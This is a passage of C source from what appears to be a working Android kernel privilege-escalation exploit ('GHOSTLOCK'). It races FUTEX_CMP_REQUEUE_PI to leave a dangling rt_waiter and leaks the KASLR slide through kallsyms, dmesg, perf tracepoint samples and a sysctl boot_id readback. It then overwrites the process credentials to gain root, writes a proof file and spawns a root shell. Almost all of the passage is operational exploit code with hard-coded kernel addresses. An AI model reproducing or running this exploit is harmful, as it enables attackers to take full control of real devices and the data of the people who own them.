  close(fd);
  if (n < 0) {
    pr_warning("slide boot_id read failed errno=%d\n", saved_errno);
    return 0;
  }
  buf[n] = 0;

  int nibble = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int v = hex_value(buf[i]);
    if (v < 0) {
      continue;
    }
    if (nibble < 0) {
      nibble = v;
      continue;
    }
    raw[out++] = (unsigned char)((nibble << 4) | v);
    nibble = -1;
  }
  if (out != 16) {
    pr_warning("slide short boot_id parse out=%d n=%zd\n", out, n);
    return 0;
  }

  uint64_t leaked = 0;
  for (int i = 0; i < 8; i++) {
    leaked |= (uint64_t)raw[i] << (i * 8);
  }
  uint64_t leaked_hi = 0;
  for (int i = 8; i < 16; i++) {
    leaked_hi |= (uint64_t)raw[i] << ((i - 8) * 8);
  }
  pr_success("slide boot_id readback pid=%d q0=%016llx q1=%016llx\n",
             getpid(), (unsigned long long)leaked,
             (unsigned long long)leaked_hi);
  /* The readback serves the READ_PAIR (see slide_stamp_build): q0 =
   * the qword at random_table[3]'s tail field, q1 = the "boot_id"
   * entry's procname pointer = link 0xffffff800a209a37 + slide. The
   * derived slide both leaks the KASLR slide directly and
   * cross-validates the prefetch oracle. */
  if (slide_stock_bootid_len > 0 &&
      strncmp(buf, slide_stock_bootid, (size_t)slide_stock_bootid_len) == 0) {
    pr_warning("slide boot_id unchanged — write did not land\n");
    return 0;
  }
  if ((leaked_hi >> 48) == 0xffff) {
    uint64_t slide = leaked_hi - SLIDE_BOOTID_STRING_IMAGE;
    uint64_t stext = KIMAGE_TEXT_BASE + slide;
    if ((slide & 0x1fffffULL) != 0) {
      pr_warning("slide readback q1=%016llx not 2MB-aligned — suspect "
                 "non-leak content\n",
                 (unsigned long long)leaked_hi);
      return 0;
    }
    pr_success("slide boot_id LEAK q0=%016llx q1=%016llx slide=%016llx "
               "stext=%016llx\n",
               (unsigned long long)leaked, (unsigned long long)leaked_hi,
               (unsigned long long)slide, (unsigned long long)stext);
    return stext;
  }
  pr_warning("slide readback changed but q1=%016llx is not a kernel "
             "pointer — non-leak content\n",
             (unsigned long long)leaked_hi);
  return 0;
}
static void slide_noop_signal(int sig) { (void)sig; }

/* Block everything except SIGUSR1 so the parked waiter is woken only by the
 * consumer's tgkill and no unrelated signal (SIGCHLD from the race child)
 * shortens or breaks the park. */
static void slide_signal_setup(void) {
  /* Handler only: blocking the whole set made the requeue caller
   * uninterruptible and it hung before its first log line. */
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = slide_noop_signal;
  sigemptyset(&sa.sa_mask);
  sigaction(SIGUSR1, &sa, NULL);
}

/* Runs the requeue race in the CHILD process; the waiter thread stamps
 * the dangling rt_waiter, parks syscall-free, and the consumer's
 * sched_setattr triggers the PI-adjust walk that erases the stamped
 * waiter (the W1/W2 gadget pair). The boot_id readback happens in the
 * parent after the 15s park window. */
void slide_child_leak_stext(void) {
  /* Distinct comm so the read chain only matches the parent task. */
  prctl(PR_SET_NAME, "glxchild", 0, 0, 0);
  slide_signal_setup();
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, slide_waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, slide_owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, slide_consumer_thread, NULL));
  pr_info("slide child threads up waiter=%d owner=%d consumer=%d\n",
          (int)waiter, (int)owner, (int)consumer);

  {
    int spins = 0;
    while (!atomic_load(&slide_waiter_waiting) ||
           !atomic_load(&slide_owner_started)) {
      usleep(1000);
      if (++spins == 3000) {
        pr_warning("slide child wait stuck waiting=%d owner_started=%d "
                   "ready=%d\n",
                   atomic_load(&slide_waiter_waiting),
                   atomic_load(&slide_owner_started),
                   atomic_load(&slide_waiter_ready));
      }
    }
  }
  pr_info("slide child both threads ready\n");

  usleep(20000);
  errno = 0;
  long rq_ret = futex_op(&slide_f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                         &slide_f_pi_target, 0);
  /* -EDEADLK = the requeue's start_proxy_lock hit the pi cycle and
   * remove_waiter() cleared the wrong task's pi_blocked_on = the dangle
   * formed; -EAGAIN/-EINVAL = the waiter's timeout won the race and
   * nothing dangles; 0/1 = requeue succeeded (no cycle seen). */
  int rq_err = errno;
  pr_info("slide child requeue ret=%ld errno=%d\n", rq_ret, rq_err);

  /* Only EDEADLK means the dangle formed (remove_waiter cleared the wrong
   * task's pi_blocked_on). 0/1 = the requeue completed without the cycle,
   * EAGAIN/EINVAL = the waiter's timeout won: nothing dangles, so the
   * walk would run against a LIVE rt_waiter on the stamper's stack and
   * corrupt it (that is the fire-1 panic in the lost-race runs). Leave
   * without firing and let the parent fork a fresh attempt. */
  if (rq_ret != -1 || rq_err != EDEADLK) {
    pr_warning("slide child no dangle (ret=%ld errno=%d), aborting "
               "attempt\n", rq_ret, rq_err);
    return;
  }

  /* The chain patches THIS task's cred (step 0 walks to the newest task,
   * which is this process), so the root check belongs here, not in the
   * parent. */
  if (getenv("GHOSTLOCK_CHAIN")) {
    while (!atomic_load(&slide_chain_finished))
      __asm__ volatile("yield" ::: "memory");
    if (atomic_load(&slide_chain_finished) > 0) {
      uint64_t ce = slide_self_cap_eff();
      pr_success("slide CHILD post uid=%d euid=%d gid=%d egid=%d "
                 "cap_eff=%016llx\n",
                 (int)getuid(), (int)geteuid(), (int)getgid(),
                 (int)getegid(), (unsigned long long)ce);
      if (getuid() == 0 || ce != 0) {
        long r0 = syscall(SYS_setuid, 0);
        long r1 = syscall(SYS_setfsuid, 0);
        uint64_t ce2 = slide_self_cap_eff();
        pr_success("slide CHILD setuid(0)=%ld errno=%d setfsuid(0)=%ld "
                   "now uid=%d euid=%d fsuid=%d cap_eff=%016llx\n",
                   r0, errno, r1, (int)getuid(), (int)geteuid(),
                   (int)syscall(SYS_setfsuid, -1),
                   (unsigned long long)ce2);
        {
          int rf = open("/data/local/tmp/rootproof",
                        O_CREAT | O_WRONLY | O_TRUNC, 0644);
          if (rf >= 0) {
            char rb[128];
            int rn = snprintf(rb, sizeof(rb),
                              "uid=%d euid=%d pid=%d cap_eff=%016llx "
                              "cap_eff_after=%016llx\n",
                              (int)getuid(), (int)geteuid(), (int)getpid(),
                              (unsigned long long)ce,
                              (unsigned long long)ce2);
            (void)write(rf, rb, (size_t)rn);
            (void)fsync(rf);
            close(rf);
          }
        }
        pr_success("slide CHILD elevated proof=/data/local/tmp/rootproof\n");
        /* A grandchild, not this process: exec would tear down the parked
         * threads (do_exit walks the dangling pi chain and panics). */
        pid_t g = fork();
        if (g == 0) {
          execl("/system/bin/sh", "sh", "-c",
                "id; cat /proc/self/status | grep -E 'Uid|CapEff'; "
                "echo ROOT-ID-DONE", (char *)NULL);
          _exit(127);
        }
        for (int i = 0; i < 100; i++) {
          int st = 0;
          if (waitpid(g, &st, WNOHANG) == g)
            break;
          usleep(50000);
        }
      } else {
        pr_warning("slide CHILD chain did not elevate (uid=%d cap_eff=%016llx)\n",
                   (int)getuid(), (unsigned long long)ce);
      }
    }
  }
  /* Park syscall-free instead of exiting: do_exit would tear down the
   * dangling pi chain and panic the boot, which would end a slide sweep.
   * The parent observes the write through /proc/sys/kernel/random/boot_id. */
  for (;;) {
    __asm__ volatile("yield" ::: "memory");
  }
}

/* round-3: direct KASLR leak via /proc/kallsyms (safe; works when addresses
 * are not restricted - common on OPPO/ColorOS debug builds) */
static int slide_leak_from_kallsyms(void) {
  FILE *f = fopen("/proc/kallsyms", "r");
  if (!f) {
    return 0;
  }
  char line[256];
  uint64_t text = 0;
  while (fgets(line, sizeof(line), f)) {
    unsigned long long addr = 0;
    char type = 0;
    char name[128] = {0};
    if (sscanf(line, "%llx %c %127s", &addr, &type, name) == 3 &&
        strcmp(name, "_text") == 0) {
      text = (uint64_t)addr;
      break;
    }
  }
  fclose(f);
  if (text >= 0xffffff8000000000ULL && (text & 0xffff) == 0) {
    kaslr_base = text;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
    pr_success("slide-kallsyms-ok pid=%d base=%016llx slide=%016llx\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide);
    return 1;
  }
  pr_warning("slide: /proc/kallsyms restricted or _text unusable\n");
  return 0;
}

/* round-3: dmesg "Kernel Offset" fallback */
static int slide_leak_from_dmesg(void) {
  FILE *f = popen("dmesg 2>/dev/null | grep 'Kernel Offset'", "r");
  if (!f) {
    return 0;
  }
  char line[256];
  int got = 0;
  unsigned long long off = 0;
  while (fgets(line, sizeof(line), f)) {
    if (sscanf(line, "%*[^:]Kernel Offset: 0x%llx", &off) == 1) {
      got = 1;
      break;
    }
  }
  pclose(f);
  if (!got) {
    pr_warning("slide: dmesg Kernel Offset unavailable\n");
    return 0;
  }
  kaslr_base = KIMAGE_TEXT_BASE + off;
  kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
  kaslr_done = 1;
  pr_success("slide-dmesg-ok pid=%d off=%016llx base=%016llx\n",
             getpid(), off, (unsigned long long)kaslr_base);
  return 1;
}


/* ---------------- exact slide via the perf tracepoint anchor ----------------
 * A PERF_TYPE_TRACEPOINT event records the interrupted IP. On this build the
 * tracepoint id 21 sample IP is always the fixup after the jopp springboard
 * call in syscall_trace_enter:
 *     0xffffff800808c144: bl jopp_springboard_blr_x8
 *     0xffffff800808c148: <-- recorded IP, link address
 * so slide = ip - 0xffffff800808c148 exactly, 4K-granular, no 2 MB grid.
 * (tools/perf_leak.c uses the same anchor; the sct/jiffies prefetch oracle
 * only moves in 2 MB steps and returned an impossible 0x200000 while the
 * anchor said 0xa0000.) */
#define SLIDE_TP_ANCHOR_ID 21
#define SLIDE_TP_ANCHOR_IP 0xffffff800808c148ULL
static uint64_t slide_tp_anchor(void)
{
  struct perf_event_attr attr;
  memset(&attr, 0, sizeof(attr));
  attr.type = PERF_TYPE_TRACEPOINT;
  attr.size = sizeof(attr);
  attr.config = SLIDE_TP_ANCHOR_ID;
  attr.sample_period = 1;
  attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_RAW;
  attr.disabled = 0;
  attr.exclude_user = 1;
  int fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
  if (fd < 0) {
    pr_warning("slide tp: open errno=%d\n", errno);
    return ~0ULL;
  }
  long pg = sysconf(_SC_PAGESIZE);
  void *buf = mmap(NULL, (size_t)pg * 9, PROT_READ | PROT_WRITE, MAP_SHARED,
                   fd, 0);
  if (buf == MAP_FAILED) {
    close(fd);
    return ~0ULL;
  }
  for (int i = 0; i < 64; i++) {
    int f = open("/proc/self/stat", O_RDONLY | O_CLOEXEC);
    if (f >= 0) {
      char b[64];
      (void)read(f, b, sizeof(b));
      close(f);
    }
    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk >= 0)
      close(sk);
    (void)syscall(SYS_getpid);
  }
  struct perf_event_mmap_page *meta = buf;
  char *data = (char *)buf + pg;
  uint64_t head = meta->data_head, tail = 0;
  uint64_t slide = ~0ULL;
  int seen = 0;
  while (tail < head && seen < 512) {
    struct perf_event_header *h = (void *)(data + (tail % ((uint64_t)pg * 8)));
    if (h->size == 0 || tail + h->size > head)
      break;
    if (h->type == PERF_RECORD_SAMPLE) {
      uint64_t ip = *(uint64_t *)((char *)h + sizeof(*h));
      seen++;
      if (ip >= 0xffffff8000000000ULL && ip < 0xffffffc400000000ULL) {
        uint64_t d = ip - SLIDE_TP_ANCHOR_IP;
        if (d < 0x400000ULL && (d & 0xfffULL) == 0) {
          slide = d;
          break;
        }
      }
    }
    tail += h->size;
  }
  munmap(buf, (size_t)pg * 9);
  close(fd);
  return slide;
}

/* cap_effective of this process, or 0 when it could not be read. */
uint64_t slide_self_cap_eff(void) {
  int sf = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
  if (sf < 0)
    return 0;
  char sb[4096];
  ssize_t sn = read(sf, sb, sizeof(sb) - 1);
  close(sf);
  if (sn <= 0)
    return 0;
  sb[sn] = 0;
  char *ce = strstr(sb, "CapEff:");
  if (!ce)
    return 0;
  return (uint64_t)strtoull(ce + 7, NULL, 16);
}

int slide_leak_kernel_base(void) {
  if (!getenv("GHOSTLOCK_NOKALLSYMS") &&
      (slide_leak_from_kallsyms() || slide_leak_from_dmesg())) {
    return 1;
  }
  if (getenv("GHOSTLOCK_DIAG")) {
    slide_diag_dump();
    return 0;
  }
  {
    const char *fs = getenv("GHOSTLOCK_SLIDE");
    if (fs) {
      slide_slide = (uint64_t)strtoll(fs, NULL, 16);
      pr_warning("slide forced by env: %016llx\n",
                 (unsigned long long)slide_slide);
    } else {
      /* Exact first: the tracepoint anchor is 4K-granular. The software
       * counter sweep and the prefetch oracle both only move in 2 MB steps,
       * so they can only confirm a slide that happens to be 2 MB aligned. */
      slide_slide = slide_tp_anchor();
      if (slide_slide != ~0ULL) {
        pr_success("slide tp anchor: slide=%016llx\n",
                   (unsigned long long)slide_slide);
      } else {
        slide_slide = slide_perf_find_slide();
        if (slide_slide == ~0ULL)
          slide_slide = slide_oracle_find_slide();
      }
    }
  }
  if (slide_slide == ~0ULL) {
    /* No verified slide: every planted VA would be garbage and the first
     * erase walk would panic. Fail the stage cleanly instead. */
    pr_error("slide: oracle failed, refusing to run the race blind\n");
    return 0;
  }
  kaslr_base = KIMAGE_TEXT_BASE + slide_slide;
  kaslr_slide = slide_slide;
  pr_success("slide oracle set kaslr_base=%016llx slide=%016llx\n",
             (unsigned long long)kaslr_base,
             (unsigned long long)kaslr_slide);
  if (getenv("GHOSTLOCK_ORACLE_ONLY")) {
    /* zero-risk mode: report the oracle result and stop before the race */
    pr_success("slide oracle-only done slide=%016llx\n",
               (unsigned long long)slide_slide);
    return 0;
  }
#ifdef CFGOPS_4_19_STYLE
  pr_warning("slide: bootid rb-gadget values derived for 4.19 "
             "(READ_PAIR=%016llx RANDOM_BOOT_ID_DATA=%016llx)\n",
             (unsigned long long)(SLIDE_READ_PAIR_IMAGE + slide_slide),
             (unsigned long long)(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE + slide_slide));
#endif
  int max_attempts = getenv("GHOSTLOCK_TRY") ? 32 : SLIDE_MAX_ATTEMPTS;
  if (getenv("GHOSTLOCK_CHAIN")) {
    /* Each attempt gets its own fork, so each chain step runs on a virgin
     * dangle with its own pi trees. A child that misses a step parks with
     * its dangle (do_exit would tear it down and panic); the parent simply
     * starts the next child and keeps watching for the proof file. */
    for (int ca = 0; ca < 12; ca++) {
      pid_t c = SYSCHK(fork());
      if (c == 0) {
        disable_rseq_for_thread();
        log_slide_child_context();
        slide_child_leak_stext();
        _exit(1);
      }
      for (int t = 0; t < 100; t++) {
        int rf = open("/data/local/tmp/rootproof", O_RDONLY | O_CLOEXEC);
        if (rf >= 0) {
          char rb[160];
          ssize_t rn = read(rf, rb, sizeof(rb) - 1);
          close(rf);
          if (rn > 0) {
            rb[rn] = 0;
            pr_success("slide chain PROOF: %s", rb);
            return 1;
          }
        }
        usleep(100000);
      }
    }
    pr_warning("slide chain: no proof after 12 children\n");
    return 0;
  }

  for (int attempt = 1; attempt <= max_attempts; attempt++) {
#ifdef SLIDE_MIRROR_MODE
    /* z3q: the walk only dereferences fake_lock as an all-zero empty
     * rt_mutex, so the .bss tail hole (slid along with the image) stands
     * in for the KernelSnitch-leaked payload page (see target.h). */
    page_base = SLIDE_MIRROR_LOCK_IMAGE + slide_slide;
    fake_lock = SLIDE_MIRROR_LOCK_IMAGE + slide_slide;
    fake_w0 = fake_lock + 0x100; /* guard-only value in slide mode */
    pr_info("slide mirror mode lock=%016zx\n", fake_lock);
#else
    page_base = prepare_good_kernel_page(PAGE_PAYLOAD_SLIDE);
    if (!page_base || !fake_lock) {
      continue;
    }
#endif

    /* The gadget write lands during the CHILD's stamp window (the
     * requeue-race cleanup erases the stamped rt_waiter). The boot_id
     * readback happens HERE, in the parent, after the child is reaped. */
    slide_capture_stock_bootid();

    const char *try_list = getenv("GHOSTLOCK_TRY");
    if (try_list && attempt > 1) {
      /* one candidate per attempt, comma separated, same boot */
      char buf[512];
      snprintf(buf, sizeof(buf), "%s", try_list);
      char *tok = strtok(buf, ",");
      for (int skip = 1; tok && skip < attempt; skip++)
        tok = strtok(NULL, ",");
      if (!tok) {
        pr_warning("slide sweep: list exhausted at attempt %d\n", attempt);
        return 0;
      }
      slide_slide = (uint64_t)strtoll(tok, NULL, 16);
      kaslr_base = KIMAGE_TEXT_BASE + slide_slide;
      kaslr_slide = slide_slide;
      pr_warning("slide sweep: attempt %d slide=%016llx\n", attempt,
                 (unsigned long long)slide_slide);
    }
    pid_t child = SYSCHK(fork());
    if (child == 0) {
      disable_rseq_for_thread();
      log_slide_child_context();
      slide_child_leak_stext();
      _exit(1);
    }

    /* Poll the readback while the child runs: the fire is synchronous, so
     * a landed W1 shows up within ~1s, and a later panic must not cost us
     * the observation. The fd is opened once: a path lookup can block when
     * a previous wrong write corrupted sysctl data. */
    uint64_t stext = 0;
    int changed = 0;
    int poll_fd = open("/proc/sys/kernel/random/boot_id",
                       O_RDONLY | O_CLOEXEC);
    int polls = getenv("GHOSTLOCK_TRY") ? 14 : 50;
    /* Tight first window. A landed W1 can be followed by the step-[9] panic
     * within microseconds, so sleeping 100ms per poll loses the observation
     * exactly in the runs that matter. Each read() is ~1-2us. */
    {
      const char *fp = getenv("GHOSTLOCK_FASTPOLL");
      long spins = fp ? strtol(fp, NULL, 0) : 150000;
      long s = 0;
      for (; s < spins && !changed; s++) {
        changed = slide_bootid_changed_fd(poll_fd);
      }
      if (changed)
        pr_success("slide FASTPOLL boot_id changed after %ld reads\n", s);
    }
    for (int poll = 0; poll < polls && !changed; poll++) {
      usleep(100000);
      changed = slide_bootid_changed_fd(poll_fd);
    }
    if (poll_fd >= 0) {
      close(poll_fd);
    }
    if (getenv("GHOSTLOCK_PROBE")) {
      /* probe readback: the UUID text, printed after the fire (silent when
       * a wrong-slide fake task hangs the caller, which identifies the
       * wrong candidate without a reboot) */
      char pb[64];
      int pfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
      ssize_t pn = pfd >= 0 ? read(pfd, pb, sizeof(pb) - 1) : -1;
      if (pfd >= 0)
        close(pfd);
      pb[pn > 0 ? pn : 0] = 0;
      pr_info("slide probe: slide=%016llx bootid=%s\n",
              (unsigned long long)slide_slide, pb);
    }
    if (changed) {
      /* The served bytes changed: with the buffer payload this is the
       * known-good signal that `slide_slide` is the real slide. */
      pr_success("slide READBACK CHANGED at slide=%016llx — candidate "
                 "confirmed\n", (unsigned long long)slide_slide);
      stext = KIMAGE_TEXT_BASE + slide_slide;
    }
    if (stext) {
      int status0 = 0;
      (void)waitpid(child, &status0, WNOHANG);
      kaslr_base = stext;
      kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
      kaslr_done = 1;
      pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx\n",
                 getpid(), (unsigned long long)kaslr_base,
                 (unsigned long long)kaslr_slide);
      return 1;
    }

    if (getenv("GHOSTLOCK_TRY")) {
      int st0 = 0;
      (void)waitpid(child, &st0, WNOHANG);
      pr_warning("slide sweep: attempt %d no write, next\n", attempt);
      continue;
    }
    int status = 0;
    SYSCHK(waitpid(child, &status, 0));

    stext = slide_read_stext();
    if (!stext) {
      pr_warning("slide attempt %d failed (child status=%d, boot_id "
                 "unchanged)\n", attempt, status);
      continue;
    }

    kaslr_base = stext;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
    pr_success("slide-kaslr-ok pid=%d base=%016llx slide=%016llx\n",
               getpid(), (unsigned long long)kaslr_base,
               (unsigned long long)kaslr_slide);
    return 1;
  }

  return 0;
}
